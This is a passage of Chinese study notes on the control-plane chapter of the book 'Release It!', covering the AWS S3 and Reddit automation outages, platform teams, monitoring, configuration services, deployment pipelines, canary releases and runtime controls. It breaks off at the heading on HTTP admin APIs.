- 例 2（更可口版）：**如果你在物理硬件上跑一个静态网络，你就不需要 IP 管理软件。** 在某个规模以下这大概是可接受的，甚至可能更具成本效益。**但一旦你迁移到带多个 VLAN 和软件交换机的 overlay 网络，没有 IP 管理你会发疯。**

> [!tip] 成本模型：固定成本 vs 可变成本
> **你的控制平面越精密，实现和运维它的成本就越高。每一个部件都代表着持续的运维成本。**
> 把它想成：**用"专职人员的固定成本"去换"加快部署、事故恢复、服务供给等的可变成本"。**
> - **规模小、变化率低** → 可能不值得。
> - **能把一个平台团队的成本摊销到数百个服务、每年数百次部署上** → 就非常合理。

> [!note] 这个成本公式不是静态的（2017 年的对照）
> **几乎每天都有新的开源运维工具发布。** 它们通常是某家大公司在"挠自己的痒"，但**这些公司发布的工具和库把整个行业都抬高了**：
> - **2007 年本书第 1 版出版时**，日志与监控**几乎完全是商业市场**；**现在几乎完全是开源的**。
> - 那时，**操作系统自动化供给**要么需要**大型商业包（六位数的许可费，再加六位数的实施费）**，要么**完全自己造**。今天，**最难的问题是在一堆极棒的替代品之间做选择！**
>
> **底线：不要以为你必须把你读到的每一样都装上一个。但也要持续评估不同方案的开销和难度。这个领域变化得相当快。**

#### 10.2 Mechanical Advantage（p194）

**定义**：**"机械优势"（mechanical advantage）是简单机械提供的人力倍增系数。** 有了机械优势，一个人能搬动远比自己重的东西。**给阿基米德一根足够长的杠杆和一个站立的地方，他声称能撬动地球本身。**

> [!warning] 关键：机械优势对善恶一视同仁
> **关键在于：机械优势既可为善，也可为恶（works for good or for ill）。**
> **高杠杆让一个人用更少的努力做出巨大的改变。** 我们希望其中大部分是有益的，比如**把新软件发布到一万台机器的机群上**。不幸的是，**自动化出错的例子比比皆是**：
> - 4.10 Force Multiplier（p80）里我们看到 **Reddit 如何被过于积极的自动化所害**；
> - 5.12 Governor（p123）模式的目标正是**减少自动化走错方向时的伤害**。

> [!info] 真实案例：2017-02-28 AWS S3 US-East-1 宕机
> **2017 年 2 月 28 日，AWS 在 US-East-1 区域的 S3 服务宕机。数以万计的公司因为自己对 S3 的硬依赖而遭受中断。互联网的很大一部分几乎陷入黑暗。** 运维人员抓狂；用户疯狂刷新状态页，直到那些状态页自己也崩了（**至少是那些本身没有托管在 S3 上的状态页**）。
>
> **S3 本身的中断持续约两小时，但所有 S3 消费者恢复健康则花了更多个小时。对 SaaS 市场的很大一块来说，那是"重启日"（reboot day）。**

> [!tip] 每一份事后复盘（postmortem）都要做的三件事
> 1. **解释发生了什么（Explain what happened）**
> 2. **道歉（Apologize）**
> 3. **承诺改进（Commit to improvement）**
>
> 作者评价：**Amazon 的那份报告在这三件事上都做得很好。**

**System Failure, Not Human Error（p195）**

Amazon 明确写道：**"一名获得授权的 S3 团队成员使用一个已建立的 playbook 执行了一条命令，本意是移除 S3 计费流程所使用的某个 S3 子系统的少量服务器。不幸的是，该命令的一个输入被错误地输入，导致被移除的服务器集合比预期的大得多。"** 稍微解读一下就能明白：**有人把命令打错了。**

> [!abstract] 最重要的一点
> 首先，**无论那个人是谁，我都深表同情**——作者也曾感受过那种"我刚刚亲手造成了一次宕机"的震惊与恐惧，**那是一种可怕的感觉。但我们应该从中学习的远不止于此。**
>
> **花点时间读一读（或重读）那份 postmortem。你会注意到："human error"（人为错误）这个词根本没有出现。这一点的重要性无论怎样强调都不过分。**
>
> **这不是人类辜负了系统，而是系统辜负了人类。——管理工具和 playbook 允许了这个错误的发生。它们把一个微小的错误放大成了巨大的后果。我们必须把它视为一次系统故障。**
>
> 这里的**"系统"指的是整个系统**——**S3 加上控制平面软件，再加上管理这一切的人工流程**。

> [!question] 第二个值得注意的点：为什么这个 playbook 以前用过却没上头条？
> 不管出于什么原因，**它以前是管用的**。我们**应该像从失败中学习一样，努力从成功中学习**。当这个 playbook 以前被使用时，条件有什么不同？以下任何一项都可能存在差异：
> - **谁执行的？有没有"第二双眼睛"（second set of eyes）？**
> - **playbook 有没有被修订过？** 有时**差错检查步骤会随时间被放松**。
> - **底层系统提供了什么反馈？** 反馈可能曾经帮助避免了先前的问题。

> [!tip] 一个反直觉的组织建议：也给"成功"做复盘
> 我们倾向于**只对结果糟糕的事故做复盘**：找原因，把任何异常标记为"根本原因"或"促成因素"。**但很多时候，那些同样的异常在"日常"运行中也存在——我们只是在事后有了后见之明，才给它们更大的权重。**
>
> **我们也有很多从成功操作中学习的机会。异常一直都在，但大多数时候它们并不导致宕机。**
>
> **给成功的变更也做 postmortem。** 看看发生了哪些变差或异常；**找出"险情"（near misses）**：
> - **有人敲了一条错误的命令，但在执行前抓住了 —— 这就是一次 near miss。**
> - **找出他们是怎么抓住的。**
> - **找出什么样的安全网本可以帮助他们抓住它、或阻止它造成伤害。**

**Automation Goes Really Fast（p196）**

AWS 那份 postmortem 里另一段极有意思的信息：

> **"虽然移除容量是一项关键的运维实践，但在本次事件中，所使用的工具允许过快地移除过多容量。我们已经修改了该工具，使其移除容量的速度更慢，并增加了保障措施，以防止在移除容量会导致任何子系统低于其最低所需容量水平时发生移除。"**

> [!warning] 与 Reddit 2016 年 8 月事故的高度相似
> 这段话之所以刺眼，是因为它与 **Reddit.com 在 2016 年 8 月**遭受的宕机极为相似。那次事故后，Reddit 报告说事件是**由其 autoscaling 服务**引发的：它观察到一个**部分迁移的 ZooKeeper 数据库**，该数据库**声称 Reddit 只需要它正在运行的服务器中的极小一部分**。于是 **autoscaler 尽职尽责地把其余的服务器都关掉了**。

> [!abstract] 贯穿这些事故的共同线索：控制平面像工业机器人
> **共同点是：自动化并不是被简单地用来执行人类管理员的意志。它更像是工业机器人——控制平面感知系统当前状态，将其与期望状态比较，并施加变更以把当前状态带入期望状态。**
>
> 在这两个案例里，**关掉一两个实例（也许更多）是完全正常的**。大多数时候，那些单独的 VM 或进程并不重要——**几千台机器里的一台没什么大不了**。但在某个点上，**自动化关掉了足够多的机器，在容量上砸出一个明显的凹痕**。
>
> **确切的阈值取决于你有多少用于应对突发（bursts）的备用容量。但一旦我们要讨论"关掉超过总服务器容量的 50%"，自动化大概就应该暂停下来，等待人类的确认：这真的是正确的行动方向吗？**

> [!tip] 人与自动化的分工原则
> **自动化没有判断力（judgment）。当它出错时，往往错得非常、非常快。等到人类察觉到问题时，问题已经是"如何恢复"而不是"如何干预"了。**
>
> **如何在不为每件事都把人放进回路（in the loop）的前提下保留人工干预？**
> - **自动化用于人类不擅长的事：重复性任务、快速响应。**
> - **人类用于自动化不擅长的事：在更高层次上感知全局态势。**

> [!note] 后续各节的写法
> 有了这个基础，我们来看控制平面的主要组件。**在每个领域，我们都会看"预算方案（budget approach）"和"凯迪拉克方案（Cadillac approach）"**（记住，这个领域变化很快）。

#### 10.3 Platform and Ecosystem（p197）

> [!abstract] 心智转变：从"拥有这个领域"到"向客户提供服务"
> 假设我们决定把监控放进平台。平台团队里肯定会有一个监控团队。**我们会期待那个团队去响应应用告警吗？绝对不会！**
>
> **相反，那个团队应该提供能力，供其他人使用。换句话说：监控团队不做监控，它提供"让别人能做自己的监控"的能力。**
> **这是一种心智转变：从"拥有（ownership）某个领域"转向"向客户提供一种服务"。**

> [!warning] 旧模式的代价：监控团队被卡在变更回路的正中间
> 这看起来是个简单的启发式，但它**立刻改变了我们看待职责的方式**。例如，**过去常见做法是监控团队实现所有具体的监控项、触发器、告警和阈值**。这把他们**直接放在了变更回路的正中间**：
> - 他们必须做一个**"监控申请单"（request for monitoring form）**让开发团队填写；
> - **对监控的调整和修改必须走一个队列 —— 也就是其他团队的收件箱**。

> [!tip] 客户中心模型下的正确做法：退后一层
> 如果我们尊重客户中心的模型，那么**监控团队就不应该实现具体的监控项。团队成员应该在"退后一层"的地方工作：他们实现的是让客户能实现自己监控项的工具。**
>
> 也就是说，监控团队可能需要构建：
> - **接收告警的基础设施**；
> - **把监控 agent 推送出去的部署工具**（如适用）；
> - **让开发者用一份 JSON 描述他们需要的监控项的脚本工具**。
>
> **这开始像是面向对象应用里创建接口了**：监控团队提供一个开发团队可以使用的接口，**实现细节由监控团队拥有，只要继续支持其契约就可以随时改变**。

**DBA 的职责划分（作者很在意的例子）**

> [!note] DBA 这个缩写的双重含义带来的混乱
> 很遗憾，**DBA 既可以指 "database administrator"，也可以指 "database architect"。职责边界多年来被模糊了。**
>
> **理想情况下，administrator 应该专注于创造一个高性能、稳定的平台，让开发团队能在其上构建任何类型的数据库。**
> 悲哀的是，**过去的技术限制让我们有了同时对"数据库服务器的健康"和"应用所用的数据模型"负责的 DBA**。当**数据模型为了让服务器高兴而被扭曲**（而不是反过来）时，就产生了大量紧张关系。**NoSQL 运动背后的很多能量，实际上就是关于重构这些职责。**

| 数据库类型 | 职责划分 |
|---|---|
| **NoSQL / 后关系型** | 平台团队里包含 DBA，**他们负责让数据库跑起来且健康、确保容量足够；数据模型归应用自己。** |
| **基于 SQL 的 RDBMS** | **局面更困难：一个应用太容易做出有害的 schema 变更，影响其他消费者。** 这导致我们**规定每个服务使用独立的物理数据库**——**资源效率不高，但它解冻（unfreeze）了开发团队，让他们能独立前进，不必为一个 DBA 注意力排队。** |

> [!question] 能不能做出一个允许安全、自治地交付到共享 SQL 数据库的平台？
> **能，但需要开发者和 DBA 双方都做出迁就。** 尤其是：**解析 SQL 去做自动化健全性检查的难度太高了。开发者和 DBA 必须就一种更简单、机器可读、可被脚本处理的格式达成一致。** 许多迁移框架提供的 **XML、JSON 或 YAML** 格式就够用了。
>
> **请记住：平台团队的目标是赋能他们的客户。团队应该努力把自己从每一个日常流程的回路中摘出去，转而专注于把安全性和性能构建进平台本身。如果你发现你的技术选择或架构让这一点非常困难，那就是改变你技术的一个好理由！**

#### 10.4 Development Is Production（p199）

> [!question] 快速想一下：说到 "dev server"，你脑子里浮现的是什么？
> 大概是一个**勉强跑着的烂摊子**：塞满旧临时文件、以人名命名的 tarball、**不在版本控制里**、没人确定是否还在用的脚本、**几年前离职的开发者的 SSH 密钥**……简而言之，**一个摇摇欲坠的大垃圾堆**。
>
> 现在再想想**你的 QA 环境**。它完全能用吗？**真的吗？** 还是有一堆**被打桩（stubbed out）的集成**？是不是有些**在生产里跑的作业在 QA 里跑不了**？数据库是不是**不太真实**，因为生产数据含 PII 不能随便复制？**你对"在 QA 通过测试意味着软件能在生产工作"有多大的信心？**

> [!tip] 如果你属于少数派
> 也许**你对 dev server 的印象是一台配置已知的新虚拟机**；也许**你对 QA 的印象是一整套由部署到生产的同一套自动化工具冲压出来的环境**，配上**上周内、已匿名化的生产数据抽样**。如果是这样，**你做得相当不错**。

> [!warning] 大多数组织把开发环境当成棚户区（shantytown）
> 那里之所以还能工作，只是因为**开发者们从附近的定居点把插线板一个接一个串起来给自己拉电**。
> - **QA 在拓扑或规模上都不匹配生产**；
> - **多个开发团队想进 QA 却进不去，因为只有一个环境。**
>
> **（提示：QA 环境没有"正确的数量"。把它们虚拟化，让每个团队都能按需创建自己的 QA 环境。）**
>
> 简而言之：**开发环境被彻底地漠视（treated with utter disregard）。**

> [!abstract] 为什么说"开发就是生产"
> 想一想这很奇怪，**因为开发者一直在创造内容**。他们构建的软件必须：
> - 进入**版本控制**（一个 service）；
> - 在 **CI** 里被构建（另一个 service）；
> - 在 **QA** 里被测试（一个 service）；
> - 被存放到**仓库**（又一个 service）。
>
> **当这些服务挂掉时，开发者就干不了活。**
>
> **打个比方：假设你们公司的内容管理系统挂了，文案人员干不了活。那至少是一次 Severity 2 的宕机，对吧？**
>
> **开发者完成工作所需的工具、服务和环境，应该按生产级 SLA 来对待。开发平台就是"创造软件"这份工作的生产环境。**

#### 10.5 System-Wide Transparency（p200）

> [!abstract] 从"实例级"到"系统级"
> 回到 Transparency（p162），我们看到**单个实例如何揭示自己的状态**——那只是关于透明性的完整故事的开头。现在我们看**如何从各个实例的信息中拼出一幅系统级健康的图景**。
>
> **第一步是定义我们要从这些努力中得到什么。把系统作为一个整体来看时，有两个根本问题需要回答：**
> 1. **用户是否获得了良好的体验？（Are users receiving a good experience?）**
> 2. **系统是否在创造我们想要的经济价值？（Is the system creating the economic value we want?）**
>
> **注意："一切都在运行吗？"这个问题不在那个清单上。**
> **即使在小规模下，我们也应该能够熬过"并非一切都在运行"的时段。在大规模下，"部分损坏"就是运行的常态——在任意给定时刻，很难找到所有实例都在运行、且没有部署也没有故障的情况。**

**Real-User Monitoring（p201）**

> [!note] 为什么实例指标推不出用户体验
> **很难从单个实例的指标推断用户是否获得了良好体验**（那需要一个**覆盖整个系统的模型**，把 **断路器**、缓存、fallback 和一大堆频繁变化的实现细节都考虑进去）。
> **相反，判断用户是否获得良好体验的最好方法是直接测量它。这被称为真实用户监控（real-user monitoring，RUM）。**
>
> **移动和 Web 应用可以内置插桩，把它们的计时和失败上报到中心服务。** 这需要大量基础设施，所以你可以考虑 **New Relic 或 Datadog** 这类服务。**如果你的规模适合自己跑，那么 AppDynamics 或 CA 的 APM 这样的本地（on-premise）软件可能适合你。** 其中一些产品还允许你**在系统边缘观察网络流量，记录 HTTP 会话用于分析或回放**。

| | **托管服务（New Relic / Datadog）** | **本地商业方案（AppDynamics 等）** | **开源方案** |
|---|---|---|---|
| **优势** | ①**启动极快**（不用建基础设施、不用配监控软件，**完全可能在一小时内开始采集数据**）；② 为**大量技术**提供 agent 和连接器，容易把所有监控集成到一处；③ **仪表盘和可视化通常更精致** | 集成容易、可视化精致 | **省掉了非常显眼的月度服务费** |
| **劣势** | ①**是商业服务，要付订阅费；随系统扩展费用也涨**——可能有一天费用变得难以接受，**但迁移到自有基础设施的切换成本同样难以接受**；② **有些公司绝对不愿意让连监控数据都穿过 Internet** | **失去了"快速启动"的优势，也有扩展费用** | ①**把工具集成到你的系统可能是个挑战；把工具彼此集成也是个挑战**；② 仪表盘和可视化**更粗糙、更不友好**；③ 有**不太显眼的成本：人力和基础设施** |

> [!tip] 作者的选型建议
> **运维/软件架构会议上有一半的厂商在这个领域，所以等你读到本书时名字可能已经变了。这个大类叫"应用性能管理（APM）"，它似乎是运维软件中最后几个尚未被开源包取代的领域之一。**
> **和别的运维软件一样，选出"理想方案"并不那么重要。重要的是把你选定的方案彻底地采用（adopt thoroughly）——不要在你的系统里留下任何"死区（dead zones）"。**
>
> **RUM 最有用的地方在于理解"当前状态和近期历史"。仪表盘和图表是最常见的可视化方式。**

**Economic Value（p202）**

> [!abstract] 为什么在"透明性"这一节谈经济学
> **有些软件作为艺术存在，有些作为娱乐存在。我们为公司写的大多数软件，是为了创造经济价值。**
> 在一节关于透明性的内容里谈软件系统的经济学可能显得奇怪，**但这正是我们能最直接地感知"我们的系统"与"我们的财务成功"之间联系的地方。**
>
> **我们的系统所创造的价值，会因为用户体验糟糕而受损；也会因为系统成本过高而受损。这就是"顶线（top line）"和"底线（bottom line）"两种效应。**
> **我们应该构建透明性，用来揭示"近期过去、当前状态、未来状态"是如何与收入和成本相连的。**

> [!tip] 顶线（收入）该看什么
> 我们的系统应该能告诉我们：**我们现在赚的钱是否和"应该赚的"一样多**。换言之：
> - **是否存在性能瓶颈，阻止我们签下更多新用户？**
> - **是否有某个关键服务正在返回错误，把人们劝退在注册之前？**
>
> 具体需求因领域而异，但你**应该计划关注**：
> 1. **观察业务流程的每一步。** 某一步是否有急剧的流失（rapid drop-off）？**某个营收流程中的服务是否在日志里抛异常？如果是，那大概正在减少你的顶线。**
> 2. **观察队列深度（queue depth）。**
>
> > [!warning] 队列深度：性能退化的第一指标
> > **队列深度是性能退化的第一指标。非零的队列深度永远意味着工作要花更长时间才能走完流程。**
> > **对许多业务交易来说，那段排队时间直接打击你的营收。**

> [!tip] 底线（净利润）来自哪些成本
> **底线 = 顶线 − 成本。** 成本来源：
> 1. **基础设施** —— 尤其在当今这个**自动伸缩、弹性、按量付费**服务的时代。**几乎每一家初创公司都有一个关于" unchecked autoscaling 因 unchecked demand 烧掉数千美元"的恐怖故事。更糟的是，那有时是失控的自动化（runaway automation）启动了过多资源的结果。**
> 2. **运维** —— **你的软件越难运维，它从人身上拿走的时间就越多。** 无论你是在 DevOps 式组织还是传统的竖井式组织里，**任何花在响应事故上的时间都是本可用于提高顶线的非计划工作。**
> 3. **平台与运行时**（一个不太可见的来源）——**有些语言编码非常快，但需要更多实例来处理特定工作负载。** 你可以通过**把关键服务迁移到占用更小或处理更快的技术上**来改善底线。**但在动手之前，先确认那是一个真正有影响的服务**——你那个"识别国家公园里拍的照片中的鸟类"的功能可能需要大量 CPU 时间，**但如果它一个月只用一次，它对你的底线就不重要。**

> [!question] 面向"近期未来"的四个问题
> 到目前为止我们谈的是当前状态和近期过去。**我们的透明性工具也应该帮助我们思考不远的将来**，比如：
> 1. 是否有**通过改善性能或减少排队来提高顶线**的机会？
> 2. 我们是否会撞上**某个瓶颈，阻止我们提高顶线**？
> 3. 是否有**通过优化服务来提高底线**的机会？我们能看到**过度扩展（overscaled）**的地方吗？
> 4. 我们能否**用更高效的实例替换那些慢的或占用大的实例**？

> [!tip] 一个可能陌生但极其有用的视角转换
> **把监控、日志采集、告警、仪表盘视为"关于经济价值"多于"关于技术可用性"，这个观念可能让人不习惯。**
> **尽管如此，如果你采纳这个视角，你会发现：决定监控什么、采集多少数据、以及如何呈现它，都变得容易了。**

**The Risk of Fragmentation（p203）**

> [!warning] 碎片化风险：同一家公司，四个互不相通的真相来源
> 常见的视角划分是"技术"与"业务"；"技术"甚至还被进一步拆成"开发"与"运维"。**大多数时候，这些利益相关方看的是由不同手段采集的不同度量。**
>
> 想象一下这种规划有多困难：**市场部用网页上的 tracking bug，销售部用 BI 工具里报的转化，运维在 Splunk 里分析日志文件，开发靠盲目的希望和直觉。** 这群人有可能就"系统运行得怎么样"达成一致吗？
>
> **更好的做法是把信息集成起来，让所有相关方通过相似的界面看到同样的数据。**

> [!note] 不同视角 ≠ 不同信息系统
> **不同的利益相关方需要不同的视角。这些视角不会都由同一个系统视图来满足，但它们应该由同一个信息系统整体来服务。**
>
> 就像 **"天气怎么样？"对园丁、飞行员和气象学家意味着截然不同的事**——**"最近怎么样？"这个问题，从 CEO 嘴里说出来和从系统管理员嘴里说出来，含义也完全不同。** 同理，**一堆 CPU 利用率图表对市场团队没有多大意义。**
>
> **你公司里的每个"特殊兴趣小组"都可能有自己最爱的仪表盘，但每个人都应该能看到：发布如何影响用户参与度，或者转化率如何影响延迟。**

**Logs and Stats（p204）**

在 Transparency（p162）我们看到**微观尺度上**良好日志与指标生成的重要性。**在系统尺度上，我们需要把所有那些数据收集起来并理解它 —— 这是日志与指标采集器（log and metrics collectors）的工作。**

| 模式 | 工作方式 | 适用场景 |
|---|---|---|
| **Push（推）** | **实例把日志通过网络推送**，通常用老而弥坚的 **syslog 协议**（RFC 5424） | **对容器特别有帮助**，因为容器**没有长期身份**，而且**常常没有本地存储** |
| **Pull（拉）** | **采集器跑在一台中心机器上**，主动联系所有已知主机**远程复制日志**；服务只需把日志写到本地文件 | 主机身份稳定的环境 |

> [!tip] 索引才是真正的价值所在
> **仅仅把所有日志弄到一台主机上只是一个小小的成就。真正的美妙之处来自于给日志建立索引（indexing）——然后你就能搜索模式、画趋势线、并在坏事发生时触发告警。**
> - **Splunk** 目前在日志索引领域占统治地位；
> - **Elasticsearch + Logstash + Kibana（ELK 三件套）** 是另一个流行的实现。

**指标（metrics）方面大体相同，但有一个区别**：信息**并不总是在文件里**。有些信息**只能通过在目标机器上运行一个程序来采样**获得，比如网络接口利用率和错误率。**这就是为什么指标采集器常常附带额外的工具来在实例上做测量。**

> [!note] 指标的时间聚合（一个非常实用的性质）
> **指标还有一个有趣的性质：你可以按时间聚合它们。**
> **大多数指标数据库为非常近期的样本保留细粒度测量，然后随着样本变老，把它们聚合到越来越大的时间跨度上。**
>
> 例如：某个 NIC 的错误率——**今天可以逐秒可用，过去七天按一分钟粒度，再往前只有按小时的聚合值**。
>
> **两个好处：① 真的省磁盘空间；② 让跨非常大时间跨度的查询成为可能。**

**What to Expose（p204）**

> [!question] 能不能只监控"关键指标"？
> **如果你能预测哪些指标会限制容量、暴露稳定性问题或揭示系统里其他裂纹，那你就只需要监控那些。但这个预测有两个问题：**
> 1. **你很可能会猜错。**
> 2. **即使猜对了，关键指标也会随时间变化。代码在变，需求模式也在变。明年烧到你的那个瓶颈，现在很可能还不存在。**
>
> 当然，你也可以**投入无限精力为所有东西都暴露指标**——**但你的系统除了采集数据之外还得干点别的**。所以作者给出了几类他**一贯发现有用**的启发式（有些开箱即得，有些需要先加代码来采集）：

| 类别 | 具体指标 |
|---|---|
| **Traffic indicators** | Page requests、page requests total、transaction counts、concurrent sessions |
| **Business transaction（每种类型）** | Number processed、number aborted、**dollar value**、transaction aging、**conversion rate**、completion rate |
| **Users** | Demographics / classification、**technographics**、registered 用户百分比、用户数、使用模式、遇到的错误、成功登录数、失败登录数 |
| **Resource pool health** | Enabled state、**total resources**（适用于 **连接池**、worker 线程池和任何其他资源池）、resources checked out、**high-water mark**、创建数、销毁数、check out 次数、**等待资源的阻塞线程数**、**线程已阻塞等待的次数** |
| **Database connection health** | `SQLException` 抛出次数、查询次数、**查询平均响应时间** |
| **Data consumption** | 实体/行数、内存与磁盘占用（footprint） |
| **Integration point health** | **断路器 状态**、**超时次数**、请求数、平均响应时间、**good responses 数**、**network errors 数**、**protocol errors 数**、**application errors 数**、**远端端点的实际 IP 地址**、当前并发请求数、**并发请求 high-water mark** |
| **Cache health** | Items in cache、cache 占用内存、**cache hit rate**、**被 GC 刷掉的条目数**、配置的上限、**创建条目所花的时间** |

> [!tip] 两个读数约定与"标称值（nominal）"的经验定义
> **所有计数器都有一个隐含的时间成分。你应该把它们都读成结尾带着"在过去 n 分钟内"或"自上次重置以来"。**
>
> 如你所见，**即使一个中等规模的系统也可能有数百个指标**。每个指标在**正常与可接受值**上都有某个范围——**可能是围绕目标值的容差，也可能是一条不应被跨越的阈值**。只要落在这个可接受范围内，该指标就是 **nominal（标称）**。通常还会有**第二个范围表示"caution（注意）"信号**，警告参数正在接近阈值。
>
> **对连续型指标，一个方便的 nominal 经验定义是："该时间段的均值 ± 两个标准差"。**
>
> **时间段的选择才是真正有趣的地方：大多数指标都有一个流量驱动的成分，所以显示出最稳定相关性的时间段会是"一周中的某个小时（hour of the week）"——比如周二下午 2 点。一个月中的哪一天意义不大。在某些行业——如旅游、鲜花、体育——最相关的度量是从某个节假日或事件开始倒着数。**
> **对零售商来说，"星期几"模式会叠加在一个强劲的"一年中的第几周"周期上。对所有组织来说，没有唯一正确的答案。**

#### 10.6 Configuration Services（p206）

> [!abstract] 配置服务是什么
> **ZooKeeper 和 etcd 这类配置服务是分布式数据库，应用可以用它们来协调自己的配置。**
> **这里的"配置"远不止实例放在 `.properties` 文件里的静态参数。** 它**确实**包括主机名、资源池大小、**超时** 这类简单设置；**但"配置"也包括实例之间的编排关系（arrangement of instances among themselves）**。
>
> **这些配置数据库可用于：编排（orchestration）、领导者选举（leader election，在有 master 节点的集群中）、或基于法定人数的共识（quorum-based consensus）。**

> [!warning] 四条务必记住的性质
> 1. **它们是用代码造的，不是魔法。它们仍然受 CAP 定理和"亚光速通信"的约束。配置服务本身就是分布式数据库。**
> 2. **它们是 scalable 但不是 elastic**：**你可以增删节点，但随着节点重新平衡数据，响应时间会退化。要接纳一个新成员、或表明一个老成员已永久离开，常常需要一次管理员操作。**
> 3. **配置服务会遭受和其他所有应用一样的网络创伤。** 会有**客户端连不上配置服务**的时候；**更糟的是，会有配置服务的节点之间彼此连不上、但客户端能连上节点的时候**。
>    **在这种情况下，客户端使用略微过时的配置必须是安全的。否则，当配置服务发生分区时，你别无选择，只能关掉应用。**
> 4. **信息并不仅仅需要从服务流向客户端实例** —— **实例也可以回报自己的版本号（或 commit SHA）和节点标识符。** 这意味着**你可以写一个程序或脚本，在一次部署之后，把系统的实际状态与期望状态对账（reconcile）**。

> [!note] 读写不对称（一个容易踩的坑）
> **对这一点要稍微小心：配置服务能承受很高的读量，但每一次写都要走某种共识机制。**
> **用它们存放变化相对缓慢的配置数据是没问题的，但它们绝对不能替代日志采集系统。**

> [!tip] 关于配置服务的四条指针
> - **确保你的实例在没有配置服务的情况下也能启动。**
> - **确保当配置不可达时，你的实例不会停止工作。**
> - **确保一个被分区的配置节点没有能力"关掉整个世界"。**
> - **跨地理区域复制。**

#### 10.7 Provisioning and Deployment Services（p207）

> [!note] 与第三部分的分工
> 本书**第三部分**会讲**如何把服务和应用设计成可部署的**。这里看的是**执行部署本身的支撑性基础设施**。
>
> **部署可能是运维工具里最被反复踩踏的领域。** 它是**开发与生产之间一个显而易见的连接点**。对某些组织来说，**部署就是"DevOps"**——这可以理解：**在许多组织里部署痛苦得荒谬，所以它是个开始改善生活的好地方。**

**Push vs Pull 两种部署方式：**

| 模式 | 工作方式 | 适用 |
|---|---|---|
| **Push（推）** | 用 **SSH 或另一个 agent**，让中心服务器**伸出去在目标机器上跑脚本**。**机器可能不知道自己的角色，角色由服务器分配。** | **长期存在的虚拟机甚至物理主机**：**设置和管理更简单**，因为它用的是 **SSH 这类商品化软件**，而不是需要自己配置和认证机制的 agent |
| **Pull（拉）** | 更依赖**机器知道自己的角色**：机器上的软件**主动联系配置服务去抓取自己角色对应的最新 bits** | **弹性伸缩**特别合适：**弹性伸缩的 VM 或容器具有短暂身份（ephemeral identities），让 push 式工具去维护"机器身份 → 角色"的映射毫无意义——那个机器身份很快就消失，再也见不到了！** |

> [!warning] 包仓库（package repository）是必需的配套
> **部署工具本身应该配上一个包仓库来增强。** 那是一个正式的"制品仓库（artifact repository）"工具还是只是一个 S3 bucket，由你决定。**但重要的是：要有一个存放"被祝福过的（blessed）二进制 bits"的位置，而且它不是从开发者的笔记本电脑上填充的。**
>
> **生产构建必须跑在一台干净的构建服务器上，使用来源已知（known provenance）的库。构建流水线应该在构建通过各种阶段时给它打标签，尤其是像单元或集成测试这样的验证步骤。**
>
> **这不是学究气，也不是为了满足安全部门而走形式：可重复的构建很重要，这样才能让"在你机器上能工作"的代码在生产里也能工作。**

> [!info] 真实案例：Build Server as Attack Vector（p208 边栏）
> **任何被广泛使用的服务器软件都会被用来发动攻击。这包括 Jenkins、Bamboo、GoCD 这样的构建服务器。**
>
> **至少有一家大型软件厂商是通过构建环境被攻击的。** 攻击者**攻陷了该厂商持续集成服务器的一个插件**。这个插件**注入了针对该厂商某位知名客户的代码**（作者私下得知）。
>
> **这家厂商把它的库放在一个受控的制品仓库里，却忽视了构建系统本身的插件——那些插件是直接从网上下载的。**

**Canary deployments（p209）**

> [!tip] 金丝雀部署
> **金丝雀（canary）部署是构建工具链的一项重要职责。这个"金丝雀"是一小组首先拿到新构建的实例。** 在一段时间内，**跑新构建的实例与跑旧构建的实例共存**（参见第 14 章 Handling Versions, p263，了解如何实现和平共存）。
> **如果金丝雀实例行为古怪，或者它们的指标变差（go south），那么这个构建就不会被推广到其余的群体。**
>
> **和构建与部署的其他每个阶段一样，金丝雀部署的目的是：在一个坏的构建触达用户之前就拒绝它。**

> [!note] 更大规模下：放置服务（placement service）
> 在更大规模下，**部署工具需要与另一个服务交互来决定放置（placement）**。那个放置服务会**决定运行多少个某服务的实例**。它**应该具备网络感知能力，以便跨网络区域放置实例以获得可用性**。通常，**它还会驱动互联层去设置 IP 地址、VLAN、负载均衡器和防火墙规则**。
>
> **到了这个规模，大概就该看看那些"平台玩家"了。**
> 即使会有一个专门的团队来维持和运维这个平台，**你也该去了解它能做什么**——**因为你的软件需要包含一份对自己"需求与期望"的描述，供平台来提供（通常作为构建制品里的一份 JSON 或 YAML 文件）。**

#### 10.8 Command and Control（p209）

> [!abstract] 前提判断：什么时候才真的需要"在线控制"
> **只有在你的实例需要很长时间才能准备好运行时，才需要在线控制（live control）。**
>
> **做个思想实验：假设任何配置变更只要 10 毫秒就能铺开，且每个实例能在另外 100 毫秒内重启完成。在那个世界里，在线控制就是麻烦多于价值** —— **每当一个实例需要被修改，最简单的方法就是杀掉它，让调度器起一个新的。**
>
> **如果你的实例跑在容器里，并从配置服务获取配置，那你恰恰就生活在那个世界里。容器启动非常快，新配置会被立即使用。**

**但现实中不是所有服务都由启动那么快的实例构成**：
- **任何基于 Oracle JVM（或 OpenJDK）的服务都需要一段"预热（warm-up）"时间**，之后 JIT 才真正发力把它变快。
- **许多服务需要在缓存里持有大量数据才能达到足够的性能**，这同样增加了启动时间。
- **如果底层基础设施用的是虚拟机而不是容器，重启可能要花好几分钟。**

**Controls to Offer（p210）**

在这些情况下，你需要找办法**向运行中的实例发送控制信号**。以下是计划时可用的简短清单：

| 控制项 | 说明 |
|---|---|
| **重置 断路器** | Reset circuit breakers |
| **调整 **连接池** 大小和 超时** | Adjust connection pool sizes and timeouts |
| **禁用特定的出向集成** | Disable specific outbound integrations |
| **重新加载配置** | Reload configuration |
| **开始/停止接受负载** | Start or stop accepting load |
| **Feature toggles** | 特性开关 |

> [!note] 不是每个服务都需要全部这些控制，但它们给了你一个起点。

> [!warning] 两个"别造"的危险按钮
> **1. 更新数据库 schema / 删除所有数据并重新播种（reseed）的控件。**
> 许多服务还暴露这类控件。**它们在测试环境里大概是有帮助的，但在生产里极其危险。** 这些控件源自**角色分工的破裂**：**开发者不信任运维能正确部署软件和跑脚本；运维不允许开发者登录生产机器去更新 schema。这种破裂本身就是一个需要修复的问题。别在你的生产代码里造一个自毁按钮（self-destruct button）！**
>
> **2. "flush cache"（清缓存）按钮。**
> 这也很危险。**它可能不是一个自毁按钮，但它是那个"把你所有大气排进太空"的按钮。** 一个清了缓存的实例**在接下来几分钟内会有非常糟糕的性能**；它还**可能在底层服务或数据库上引发一次 Dogpile**。**有些类型的服务在其工作集（working set）被加载进内存之前根本无法响应。**

**Sending Commands（p210）**

决定了暴露哪些控件之后，还有一个问题：**如何把操作者的意图传达到实例本身**。

> [!tip] 最简单方案：HTTP admin API
